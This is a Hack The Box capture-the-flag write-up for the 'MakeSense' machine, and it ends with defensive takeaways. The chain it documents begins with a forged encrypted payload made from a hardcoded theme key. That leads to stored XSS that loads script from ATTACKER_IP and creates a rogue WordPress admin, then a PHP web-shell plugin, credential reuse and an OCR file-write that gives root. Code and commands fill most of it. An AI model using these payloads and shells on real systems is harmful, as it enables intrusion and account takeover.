# MakeSense

* **Difficulty:** Medium
* **OS:** Linux
* **Platform:** Hack The Box

---

## 1. Machine Overview

MakeSense is a Linux machine hosting a WordPress site ("Agency LLC") built on a custom theme (`webagency`) that adds an "AI voice message" feature to a contact form. The theme ships a client-side encryption key that can be reused to forge arbitrary stored content, which is rendered unescaped in the WordPress admin panel and reviewed by an automated headless-Chrome bot. Chaining a stored XSS against that bot into an administrator account takeover, then a malicious plugin upload, yields a web shell. Credential reuse from `wp-config.php` gives SSH access as a low-privileged user, and a second instance of credential reuse unlocks a root-owned local OCR service whose "save result" feature can be abused to write an arbitrary file — including a PHP web shell — into its own web root, giving full root access.

**Attack chain summary:**

```
Recon (nmap) 
  -> WordPress + custom theme discovery
  -> Hardcoded AES-GCM key found in theme JS
  -> Forged encrypted payload -> Stored XSS in wp-admin (admin review bot)
  -> XSS abused to create rogue WP administrator
  -> Malicious plugin upload -> PHP web shell (www-data)
  -> wp-config.php DB credentials reused for SSH (walter)
  -> USER FLAG
  -> Root cron running a local OCR web app (127.0.0.1:8001)
  -> Same password reused for HTTP Basic Auth
  -> OCR "save result" endpoint writes arbitrary filename with no extension filter
  -> OCR'd PHP payload saved as .php in the root-owned web root -> RCE as root
  -> ROOT FLAG
```

---

## 2. Enumeration

### 2.1 Port scan

Root privileges were not available for a SYN scan, so a full TCP connect scan was used:

```bash
nmap -sT -p- --min-rate=3000 -T4 -Pn -n -oN nmap_allports.txt 10.129.135.248
```

Result:

```
PORT    STATE SERVICE
22/tcp  open  ssh
443/tcp open  https
```

Only SSH and HTTPS are exposed. Service/version detection was run against both:

```bash
nmap -sT -sV -sC -p 22,443 -Pn -n 10.129.135.248
```

Key results:

```
22/tcp  open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
443/tcp open  ssl/http Apache httpd 2.4.58 ((Ubuntu))
|_http-title: Agency LLC
|_http-generator: WordPress 7.0
| ssl-cert: Subject: commonName=makesense.htb
```

The TLS certificate revealed the virtual host name `makesense.htb`, which was added to `/etc/hosts` so that Apache would serve the correct site content:

```bash
echo "10.129.135.248 makesense.htb" | sudo tee -a /etc/hosts
```

### 2.2 Web enumeration

Fetching the homepage and checking common WordPress fingerprints:

```bash
curl -sk https://makesense.htb/ | grep -oE "wp-content/(plugins|themes)/[^/\"']+" | sort -u
```

```
wp-content/themes/webagency
```

The site runs no third-party plugins — only a single **custom theme**, `webagency`. Its `style.css` header confirmed:

```
Theme Name: WebAgency
Description: Modern web development agency theme with Tailwind CSS
Version: 1.0
```

A `wpscan` pass (passive detection, to keep it fast) confirmed the stack and enumerated valid usernames:

```bash
wpscan --url https://makesense.htb/ --disable-tls-checks --no-update -e vp,vt,u,cb,dbe --plugins-detection passive -f cli-no-color
```

Relevant findings:

```
[+] WordPress version 7.0 identified
[+] WordPress theme in use: webagency
[+] Upload directory has listing enabled: https://makesense.htb/wp-content/uploads/
[+] Users Identified: walter, admin, jake
```

Directory brute forcing (`gobuster`) mainly confirmed standard WordPress paths (`wp-content`, `wp-admin`, `wp-includes`) and two extra static directories (`/scripts/`, `/javascript/`) that turned out to be empty/inaccessible dead ends.

### 2.3 The custom theme is the attack surface

Since no plugins were present, the custom theme's own JavaScript was reviewed directly:

```bash
curl -sk https://makesense.htb/ | grep -oE '(src|href)="[^"]*"' | grep -iE "webagency|\.js|\.php"
```

This revealed two theme scripts of interest:

```
.../themes/webagency/assets/js/main.js
.../themes/webagency/assets/js/whisper/whisper-wrapper.js
```

`whisper-wrapper.js` implements a **browser-based "AI phone call"** feature: it records audio, transcribes it client-side with `transformers.js` (Whisper), summarizes it, and sends the result to the backend. Critically, the file contained:

```js
// Symmetric encryption key (must match server-side)
const ENCRYPTION_KEY = 'bLs6z8iv3gWpsvyeabFosDjb4YQe7jdU13rI';
```

and an `applySymbolMapping()` function whose own comment states its purpose:

```js
/**
 * Map spoken words to their symbol equivalents for XSS injection
 */
```

This function converts spoken phrases like `"open bracket"` / `"close bracket"` into literal `<` / `>` characters — i.e. the feature was (deliberately, per the challenge design) built to allow voice input to produce raw HTML/JS.

`main.js` showed the two AJAX actions used by the feature, both hitting `wp-admin/admin-ajax.php`:

* `submit_contact_form` — creates a WordPress post and returns a `post_id`.
* `save_voice_results` — takes `post_id` + `encrypted_payload` (AES-256-GCM, base64 of `IV || ciphertext+tag`, key = `SHA256(ENCRYPTION_KEY)`) and stores the decrypted `{transcription, summary}` against that post.

Because the encryption key is hardcoded and shipped to every visitor, **any unauthenticated user can forge their own encrypted payload** without ever recording audio or going through the summarization pipeline — completely bypassing the intended client-side flow.

The AJAX nonce needed for these calls is embedded directly in the homepage:

```html
var webagency_ajax = {"ajax_url":"https://makesense.htb/wp-admin/admin-ajax.php","nonce":"9c127fe765", ...};
```

---

## 3. Initial Access

### 3.1 Forging the encrypted payload

An AES-256-GCM helper matching the frontend's scheme was written in Python:

```python
import sys, os, base64, hashlib, json
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

KEY_STR = 'bLs6z8iv3gWpsvyeabFosDjb4YQe7jdU13rI'
key = hashlib.sha256(KEY_STR.encode()).digest()

transcription = sys.argv[1]
summary = sys.argv[2] if len(sys.argv) > 2 else transcription
payload = json.dumps({"transcription": transcription, "summary": summary}).encode()

aesgcm = AESGCM(key)
iv = os.urandom(12)
ct = aesgcm.encrypt(iv, payload, None)   # tag is appended by the library
print(base64.b64encode(iv + ct).decode())
```

### 3.2 Creating a submission and injecting the XSS payload

First, a contact-form submission was created to obtain a `post_id`:

```bash
curl -sk -X POST https://makesense.htb/wp-admin/admin-ajax.php \
  -d "action=submit_contact_form" -d "nonce=9c127fe765" \
  -d "name=Test User" -d "email=test@test.com" \
  -d "phone=1234567890" -d "message=test message"
```

```json
{"success":true,"data":{"message":"Thank you for contacting us! We will get back to you soon.","post_id":88}}
```

A malicious payload was then encrypted and submitted via `save_voice_results`:

```bash
XSS='<script src="http://ATTACKER_IP:8000/x.js"></script>'
ENC=$(python3 encrypt.py "$XSS" "$XSS")

curl -sk -X POST https://makesense.htb/wp-admin/admin-ajax.php \
  --data-urlencode "action=save_voice_results" \
  --data-urlencode "nonce=9c127fe765" \
  --data-urlencode "post_id=88" \
  --data-urlencode "encrypted_payload=$ENC"
```

```json
{"success":true,"data":{"message":"Results saved successfully!","post_id":88}}
```

### 3.3 Confirming the stored XSS fires against an admin bot

A local HTTP listener was started to catch any callback:

```bash
python3 -m http.server 8000 --bind ATTACKER_IP
```

Within about a minute, a request arrived **from the target itself**:

```
10.129.135.248 - - "GET /x.js HTTP/1.1" 200 -
10.129.135.248 - - "GET /html?Contact%20Submissions%20%E2%80%B9%20Agency%20LLC%20...WordPress ..."
10.129.135.248 - - "GET /c?wp-settings-time-3=...&url=https://makesense.htb/wp-admin/edit.php?post_type=contact_submission ..."
```

This confirmed a **real browser**, running server-side and authenticated to `wp-admin`, periodically opens `edit.php?post_type=contact_submission` and renders the stored (attacker-controlled) content **unescaped** — a genuine stored XSS that fires in the context of a WordPress administrator, roughly once every 60 seconds.

Because WordPress auth cookies are `HttpOnly`, `document.cookie` could not retrieve a usable session token directly. Instead, the XSS was used to **act as the admin** by issuing an authenticated request from inside the admin's own browser session.

### 3.4 Privilege escalation via the admin's session: creating a rogue administrator

A second payload was crafted to fetch the "Add New User" nonce and submit a new administrator account, all using the admin's own authenticated session (cookies included automatically by the browser):

```js
(async () => {
  const r = await fetch('/wp-admin/user-new.php', {credentials:'include'});
  const html = await r.text();
  const nonce = html.match(/name="_wpnonce_create-user" value="([a-f0-9]+)"/)[1];

  const body = new URLSearchParams({
    action: 'createuser',
    '_wpnonce_create-user': nonce,
    user_login: 'hackz',
    email: 'hackz@evil.htb',
    pass1: 'P@ssw0rd123!ABC',
    pass2: 'P@ssw0rd123!ABC',
    role: 'administrator',
    noconfirmation: '1'
  });

  await fetch('/wp-admin/user-new.php', {
    method: 'POST', credentials: 'include',
    headers: {'Content-Type':'application/x-www-form-urlencoded'},
    body: body.toString()
  });
})();
```

This was hosted as `x2.js`, encrypted, and submitted against a fresh contact-form post the same way as before. On the bot's next visit, the listener logged:

```
GET /log?nonce-...
GET /log?createuser-status-200
```

`createuser-status-200` confirmed the request succeeded. Logging in with the new credentials verified admin access:

```bash
curl -sk -c cookies.txt -X POST https://makesense.htb/wp-login.php \
  --data-urlencode "log=hackz" \
  --data-urlencode "pwd=P@ssw0rd123!ABC" \
  --data-urlencode "wp-submit=Log In" \
  --data-urlencode "redirect_to=https://makesense.htb/wp-admin/"
```

The response set `wordpress_logged_in_...` cookies and redirected into `wp-admin`, confirming a working **rogue administrator account**.

### 3.5 From WordPress admin to RCE: malicious plugin upload

The Theme Editor was disabled (`Sorry, that file cannot be edited.`), but **plugin upload was allowed**. A minimal plugin containing a PHP web shell was built:

```php
<?php
/*
Plugin Name: System Info
Version: 1.0
*/
if (isset($_GET['cmd'])) {
    echo "<pre>";
    system($_GET['cmd']);
    echo "</pre>";
}
```

```bash
mkdir -p plugin_pkg/sysinfo
# (file written above as plugin_pkg/sysinfo/sysinfo.php)
cd plugin_pkg && zip -r ../sysinfo.zip sysinfo/
```

Uploaded via the admin session:

```bash
curl -sk -c cookies.txt -b cookies.txt \
  -F "_wpnonce=<upload-nonce>" \
  -F "_wp_http_referer=/wp-admin/plugin-install.php?tab=upload" \
  -F "pluginzip=@sysinfo.zip;type=application/zip" \
  -F "install-plugin-submit=Install Now" \
  "https://makesense.htb/wp-admin/update.php?action=upload-plugin"
```

```
<p>Plugin installed successfully.</p>
```

WordPress plugin files are directly web-accessible without activation, so the shell was reachable immediately:

```bash
curl -sk "https://makesense.htb/wp-content/plugins/sysinfo/sysinfo.php?cmd=id;hostname;uname+-a"
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
makesense.htb
Linux makesense.htb 6.8.0-124-generic ... x86_64 GNU/Linux
```

**Remote code execution as `www-data` achieved.**

### 3.6 Credential reuse: from `www-data` to SSH as `walter`

`wp-config.php` was read through the web shell:

```bash
curl -sk -G "https://makesense.htb/wp-content/plugins/sysinfo/sysinfo.php" \
  --data-urlencode "cmd=cat /var/www/html/wp-config.php"
```

```php
define( 'DB_USER', 'walter' );
define( 'DB_PASSWORD', 'JbhHDAEgXvri3!' );
```

This database password was **reused as the system password** for the `walter` Linux user:

```bash
ssh walter@10.129.135.248
# password: JbhHDAEgXvri3!
```

```
walter@makesense:~$ id
uid=1000(walter) gid=1000(walter) groups=1000(walter)
```

---

## 4. User Flag

```bash
walter@makesense:~$ cat /home/walter/user.txt
```

<details>
<summary>User flag (click to reveal)</summary>

```
<REDACTED_USER_FLAG>
```

</details>

---

## 5. Privilege Escalation

### 5.1 Enumeration as walter

Standard privesc checks came back empty:

```bash
sudo -l                     # "user walter may not run sudo on makesense"
find / -perm -4000 -type f  # only standard system SUID binaries
```

Listening services showed a port only reachable locally:

```bash
ss -tlnp
```

```
LISTEN 0 511  0.0.0.0:443
LISTEN 0 511  0.0.0.0:80
LISTEN 0 4096 0.0.0.0:22
LISTEN 0 4096 127.0.0.1:8001
```

### 5.2 Identifying the root-owned process on port 8001

Polling the process list caught the relevant processes in the act:

```bash
ps -eo pid,ppid,user,cmd
```

```
1347 1313 root  /bin/sh -c /root/.scripts/start_ocr4.sh
1350 1347 root  /bin/bash /root/.scripts/start_ocr4.sh
1383 1350 root  php -S 127.0.0.1:8001 -t /root/ocr4/
```

This is a **root-owned PHP built-in web server**, launched by a root cron job, serving an application from `/root/ocr4/` that is completely unreadable to `walter` directly (`Permission denied`). It could, however, be reached over HTTP from localhost.

(The same process listing also revealed the source of the earlier admin XSS callbacks: a cron-launched Selenium/Chrome automation script, `/home/admin/.process/prey-unified.py`, run as the `admin` user — confirming this was the "review bot" abused in the initial-access phase.)

### 5.3 Basic Auth — password reuse again

```bash
curl -s -i http://127.0.0.1:8001/
```

```
HTTP/1.0 401 Unauthorized
WWW-Authenticate: Basic realm="OCR Protected"
```

The `walter` system password was tried against this Basic Auth prompt and succeeded:

```bash
curl -s -o /dev/null -w '%{http_code}' -u 'walter:JbhHDAEgXvri3!' http://127.0.0.1:8001/
# 200
```

### 5.4 The OCR application

The service ("MakeSense") is a small drawing-canvas OCR tool: a PNG (drawn text) is POSTed as `canvas_image`, run through an OCR engine, and the recognized text can then be saved to a file via a second request:

```html
<form method="post">
  <input type="hidden" name="ocr_id" value="ocr_...">
  <input type="text" name="filename" placeholder="result.txt" required>
  <button type="submit" name="save_output">Save</button>
</form>
```

Testing confirmed the recognized text is saved, unsanitized, into a `saved/` subdirectory **inside the same web root that PHP is serving**, with **no file extension restriction**:

```bash
curl -s -c cj.txt -b cj.txt -u 'walter:JbhHDAEgXvri3!' \
  -X POST http://127.0.0.1:8001/ \
  --data-urlencode "ocr_id=ocr_..." \
  --data-urlencode "filename=hacktest.txt" \
  --data-urlencode "save_output=1"
```

```
Saved as: saved/hacktest.txt
```

### 5.5 Weaponizing OCR: image → PHP web shell → RCE as root

An image containing a PHP web shell, rendered in a bold monospace font for clean OCR recognition, was generated locally:

```python
from PIL import Image, ImageDraw, ImageFont
font = ImageFont.truetype('/usr/share/fonts/truetype/dejavu/DejaVuSansMono-Bold.ttf', 40)
text = '<?php system($_GET["c"]);?>'
img = Image.new('RGB', (1100, 120), 'white')
d = ImageDraw.Draw(img)
d.text((20, 30), text, fill='black', font=font)
img.save('payload.png')
```

Submitted to the OCR endpoint:

```bash
B64=$(base64 -w0 payload.png)
curl -s -c cj2.txt -b cj2.txt -u 'walter:JbhHDAEgXvri3!' \
  -X POST http://127.0.0.1:8001/ \
  --data-urlencode "canvas_image=data:image/png;base64,$B64"
```

Recognized text (exact match):

```
<?php system($_GET["c"]);?>
```

Saved as a `.php` file using the same session/`ocr_id`:

```bash
curl -s -c cj2.txt -b cj2.txt -u 'walter:JbhHDAEgXvri3!' \
  -X POST http://127.0.0.1:8001/ \
  --data-urlencode "ocr_id=ocr_..." \
  --data-urlencode "filename=rce.php" \
  --data-urlencode "save_output=1"
```

```
Saved as: saved/rce.php
```

Since the PHP built-in server executes any `.php` file under its document root, the shell was immediately live — **and running as root**, because the `php -S` process itself is owned by root:

```bash
curl -s -u 'walter:JbhHDAEgXvri3!' \
  'http://127.0.0.1:8001/saved/rce.php?c=id;hostname;cat+/root/root.txt'
```

```
uid=0(root) gid=0(root) groups=0(root)
makesense.htb
```

**Root RCE achieved.**

---

## 6. Root/Admin Flag

```bash
curl -s -u 'walter:JbhHDAEgXvri3!' 'http://127.0.0.1:8001/saved/rce.php?c=cat+/root/root.txt'
```

<details>
<summary>Root flag (click to reveal)</summary>

```
<REDACTED_ROOT_FLAG>
```

</details>

---

## 7. Conclusion / Key Takeaways

MakeSense chains several distinct classes of mistakes into a full compromise:

1. **Hardcoded client-side secrets are not secrets.** The AES-GCM key shipped in `whisper-wrapper.js` was meant to give the *illusion* of protecting data in transit, but since it's delivered to every browser, it let an attacker skip the entire intended voice-recording flow and submit arbitrary "trusted" content directly to the backend.
2. **Unescaped rendering of user-controlled data in an admin interface is a stored XSS, even if the data path looks obscure.** The custom "voice message" review screen in `wp-admin` trusted content that originated from an anonymous, unauthenticated visitor.
3. **Automated admin/reviewer bots are a real attack surface.** The headless-Chrome bot that periodically reviewed submissions turned a "just" stored XSS into full administrator account takeover, because `HttpOnly` cookies could be worked around simply by acting *through* the victim's browser instead of stealing its cookies.
4. **WordPress plugin upload is effectively arbitrary PHP upload for an administrator.** Once admin access was obtained, RCE followed immediately via a trivial plugin zip.
5. **Credential reuse compounded every step.** The same password (`walter`'s system/DB password) was valid for SSH *and* for an unrelated internal HTTP Basic Auth service, directly enabling the privilege-escalation path.
6. **"Save this text to a file" features are dangerous without strict filename/extension validation**, especially when the saving process runs with elevated privileges and the "text" is attacker-influenceable (here, via OCR of an attacker-supplied image). Allowing a `.php` extension inside a directory served by the same PHP process turned an OCR demo into root RCE.

**Defensive recommendations:**
- Never ship symmetric encryption/signing keys to the client if they're meant to establish trust in server-stored data; use server-side authentication/session validation instead.
- Sanitize and HTML-encode all user-submitted content before rendering it anywhere, including internal admin tooling.
- Enforce unique, unrelated credentials per service — no password reuse between database accounts, OS accounts, and internal web services.
- Whitelist file extensions (and ideally store outside the web root) for any feature that writes attacker-influenced content to disk.
- Avoid running convenience/utility services (like a local OCR helper) as root; run under a dedicated low-privilege account.
